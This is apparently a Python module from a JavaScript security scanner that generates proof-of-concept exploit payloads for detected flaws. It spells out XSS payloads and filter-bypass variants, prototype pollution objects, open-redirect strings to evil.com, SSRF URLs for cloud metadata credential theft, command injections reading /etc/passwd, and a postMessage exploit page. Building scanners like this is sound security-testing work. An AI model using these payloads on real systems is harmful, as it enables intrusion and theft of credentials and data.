"""
Smart Payload Generator
=======================

Context-aware payload generation that adapts to:
- Sink type (innerHTML vs eval vs location.href)
- Quote context (' vs " vs `)
- Framework (React, Vue, Angular)
- Encoding requirements

This replaces generic payloads with ones that ACTUALLY WORK.
"""

import logging
import re
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass
from jsanalyzer.core.finding import Finding, VulnerabilityType

logger = logging.getLogger(__name__)


@dataclass
class PayloadContext:
    """Context information for payload generation."""
    sink_type: str
    quote_char: Optional[str]  # ', ", `, or None
    framework: Optional[str]  # react, vue, angular, etc.
    encoding: Optional[str]  # html, url, js, etc.
    
class SmartPayloadGenerator:
    """
    Generates context-aware exploit payloads.
    
    Instead of generic `<script>alert(1)</script>`, generates:
    - innerHTML: `<img src=x onerror=alert(1)>`
    - eval: `;alert(1);//`
    - React: `{"__html":"<img src=x onerror=alert(1)>"}`
    """
    
    def generate(self, finding: Finding) -> Dict[str, any]:
        """
        Generate smart payload for a finding.
        
        Args:
            finding: Security finding
            
        Returns:
            Dict with payload, explanation, and variants
        """
        vuln_type = finding.vulnerability_type
        sink = finding.metadata.get("sink", "unknown")
        source = finding.metadata.get("source", "unknown")
        
        # Detect context
        context = self._detect_context(finding, sink)
        
        # Generate payload based on vulnerability type
        if vuln_type in [VulnerabilityType.DOM_XSS, VulnerabilityType.REFLECTED_XSS, VulnerabilityType.STORED_XSS]:
            return self._generate_xss_payload(context, sink)
        elif vuln_type == VulnerabilityType.PROTOTYPE_POLLUTION:
            return self._generate_prototype_payload(context)
        elif vuln_type == VulnerabilityType.OPEN_REDIRECT:
            return self._generate_redirect_payload(context)
        elif vuln_type == VulnerabilityType.SSRF:
            return self._generate_ssrf_payload(context)
        elif vuln_type == VulnerabilityType.INSECURE_POSTMESSAGE:
            return self._generate_postmessage_payload(context)
        elif vuln_type == VulnerabilityType.COMMAND_INJECTION:
            return self._generate_command_payload(context)
        else:
            return self._generate_generic_payload(vuln_type)
    
    def _detect_context(self, finding: Finding, sink: str) -> PayloadContext:
        """Detect payload context from code."""
        code = (finding.location.code_snippet if finding.location else "") or ""
        
        # Detect quote character
        quote_char = self._detect_quote_char(code, sink)
        
        # Detect framework
        framework = self._detect_framework(code)
        
        # Detect encoding
        encoding = self._detect_encoding(code)
        
        return PayloadContext(
            sink_type=sink,
            quote_char=quote_char,
            framework=framework,
            encoding=encoding
        )
    
    def _detect_quote_char(self, code: str, sink: str) -> Optional[str]:
        """Detect which quote character is used around the injection point."""
        # Look for patterns like: element.innerHTML = '...' or "..." or `...`
        patterns = [
            (r"['\"]", "'"),  # Single quote
            (r'["]', '"'),     # Double quote
            (r'[`]', '`'),     # Backtick
        ]
        
        for pattern, char in patterns:
            if re.search(f"{re.escape(sink)}.*?{pattern}", code):
                return char
        
        return None
    
    def _detect_framework(self, code: str) -> Optional[str]:
        """Detect JavaScript framework from code."""
        if "dangerouslySetInnerHTML" in code or "React" in code or "jsx" in code.lower():
            return "react"
        elif "v-html" in code or "Vue" in code:
            return "vue"
        elif "[innerHTML]" in code or "Angular" in code:
            return "angular"
        elif "{@html" in code or "Svelte" in code:
            return "svelte"
        return None
    
    def _detect_encoding(self, code: str) -> Optional[str]:
        """Detect if encoding is applied."""
        if "encodeURIComponent" in code or "encodeURI" in code:
            return "url"
        elif "DOMPurify" in code or "sanitize" in code:
            return "sanitized"
        elif "escape" in code or "escapeHtml" in code:
            return "html"
        return None
    
    def _generate_xss_payload(self, context: PayloadContext, sink: str) -> Dict[str, any]:
        """Generate XSS payload based on sink type."""
        sink_lower = sink.lower()
        
        # Code execution sinks
        if "eval" in sink_lower or "function" in sink_lower:
            payload = self._xss_eval_context(context)
        
        # HTML sinks
        elif "innerhtml" in sink_lower or "outerhtml" in sink_lower:
            payload = self._xss_html_context(context)
        
        # document.write
        elif "document.write" in sink_lower:
            payload = self._xss_document_write(context)
        
        # setAttribute
        elif "setattribute" in sink_lower:
            payload = self._xss_attribute_context(context)
        
        # location.href
        elif "location" in sink_lower or "href" in sink_lower:
            payload = self._xss_url_context(context)
        
        # React
        elif context.framework == "react":
            payload = self._xss_react_context(context)
        
        # Vue
        elif context.framework == "vue":
            payload = self._xss_vue_context(context)
        
        # Angular
        elif context.framework == "angular":
            payload = self._xss_angular_context(context)
        
        # Default
        else:
            payload = '<img src=x onerror=alert(document.domain)>'
        
        return {
            "payload": payload,
            "explanation": f"Payload adapted for {sink} sink in {context.framework or 'vanilla JS'} context",
            "variants": self._generate_xss_variants(payload, context)
        }
    
    def _xss_eval_context(self, context: PayloadContext) -> str:
        """Payload for eval() or Function() sink."""
        if context.quote_char == "'":
            return "';alert(document.domain);//"
        elif context.quote_char == '"':
            return '";alert(document.domain);//'
        elif context.quote_char == '`':
            return '`;alert(document.domain);//'
        else:
            return ';alert(document.domain);//'
    
    def _xss_html_context(self, context: PayloadContext) -> str:
        """Payload for innerHTML/outerHTML."""
        # If quotes detected, break out first
        if context.quote_char:
            return f'{context.quote_char}><img src=x onerror=alert(1)><{context.quote_char}'
        return '<img src=x onerror=alert(document.domain)>'
    
    def _xss_document_write(self, context: PayloadContext) -> str:
        """Payload for document.write()."""
        return '<script>alert(document.domain)</script>'
    
    def _xss_attribute_context(self, context: PayloadContext) -> str:
        """Payload for setAttribute (depends on attribute)."""
        # For href, src, action attributes
        return 'javascript:alert(document.domain)'
    
    def _xss_url_context(self, context: PayloadContext) -> str:
        """Payload for location.href assignment."""
        return 'javascript:alert(document.domain)'
    
    def _xss_react_context(self, context: PayloadContext) -> str:
        """Payload for React dangerouslySetInnerHTML."""
        return '{"__html":"<img src=x onerror=alert(document.domain)>"}'
    
    def _xss_vue_context(self, context: PayloadContext) -> str:
        """Payload for Vue v-html."""
        return '<img src=x onerror=alert(document.domain)>'
    
    def _xss_angular_context(self, context: PayloadContext) -> str:
        """Payload for Angular [innerHTML]."""
        return '<img src=x onerror=alert(document.domain)>'
    
    def _generate_xss_variants(self, base_payload: str, context: PayloadContext) -> List[str]:
        """Generate payload variants for bypassing filters."""
        variants = [base_payload]
        
        # Event handler variants
        if "<img" in base_payload:
            variants.extend([
                '<svg onload=alert(1)>',
                '<iframe src=javascript:alert(1)>',
                '<body onload=alert(1)>',
                '<input onfocus=alert(1) autofocus>',
            ])
        
        # Encoding variants
        if "alert" in base_payload:
            variants.extend([
                base_payload.replace("alert", "prompt"),
                base_payload.replace("alert", "confirm"),
                base_payload.replace("alert(1)", "alert`1`"),  # Template literal
            ])
        
        return variants[:5]  # Limit to 5 variants
    
    def _generate_prototype_payload(self, context: PayloadContext) -> Dict[str, any]:
        """Generate Prototype Pollution payload."""
        payloads = [
            '{"__proto__":{"isAdmin":true}}',
            '{"constructor":{"prototype":{"isAdmin":true}}}',
            '?__proto__[isAdmin]=true',  # URL-based
        ]
        
        return {
            "payload": payloads[0],
            "explanation": "Prototype pollution via __proto__ injection",
            "variants": payloads
        }
    
    def _generate_redirect_payload(self, context: PayloadContext) -> Dict[str, any]:
        """Generate Open Redirect payload."""
        payloads = [
            '//evil.com',  # Protocol-relative
            'https://evil.com',
            '\\\\evil.com',  # Backslash bypass
            '@evil.com',  # @ bypass
            'https://target.com@evil.com',  # Credential bypass
        ]
        
        return {
            "payload": payloads[0],
            "explanation": "Protocol-relative URL to bypass domain checks",
            "variants": payloads
        }
    
    def _generate_ssrf_payload(self, context: PayloadContext) -> Dict[str, any]:
        """Generate SSRF payload."""
        payloads = [
            'http://169.254.169.254/latest/meta-data/',  # AWS metadata
            'http://127.0.0.1:8080/admin',  # Localhost
            'http://metadata.google.internal/',  # GCP metadata
            'http://192.168.1.1/',  # Internal network
            'file:///etc/passwd',  # File protocol
        ]
        
        return {
            "payload": payloads[0],
            "explanation": "AWS metadata endpoint for credential theft",
            "variants": payloads
        }
    
    def _generate_postmessage_payload(self, context: PayloadContext) -> Dict[str, any]:
        """Generate postMessage exploit."""
        payload = '''<iframe src="https://target.com"></iframe>
<script>
window.frames[0].postMessage(
  '{"action":"redirect","url":"https://evil.com"}',
  '*'
);
</script>'''
        
        return {
            "payload": payload,
            "explanation": "postMessage exploit with wildcard origin",
            "variants": [payload]
        }
    
    def _generate_command_payload(self, context: PayloadContext) -> Dict[str, any]:
        """Generate Command Injection payload."""
        payloads = [
            '; cat /etc/passwd',
            '| cat /etc/passwd',
            '`cat /etc/passwd`',
            '$(cat /etc/passwd)',
            '& cat /etc/passwd &',
        ]
        
        return {
            "payload": payloads[0],
            "explanation": "Command injection via semicolon separator",
            "variants": payloads
        }
    
    def _generate_generic_payload(self, vuln_type: VulnerabilityType) -> Dict[str, any]:
        """Generic payload for unknown types."""
        return {
            "payload": "# Manual testing required",
            "explanation": f"No smart payload available for {vuln_type.value}",
            "variants": []
        }


def enrich_findings_with_payloads(findings: List[Finding]) -> List[Finding]:
    """
    Enrich findings with smart payloads.
    
    Args:
        findings: List of findings
        
    Returns:
        Same list with payloads added to metadata
    """
    generator = SmartPayloadGenerator()
    
    for finding in findings:
        payload_data = generator.generate(finding)
        
        # Add to metadata
        finding.metadata["smart_payload"] = payload_data
        
        # Also update the poc field
        finding.poc = payload_data["payload"]
        
        logger.debug(f"Generated smart payload for {finding.title[:50]}")
    
    return findings
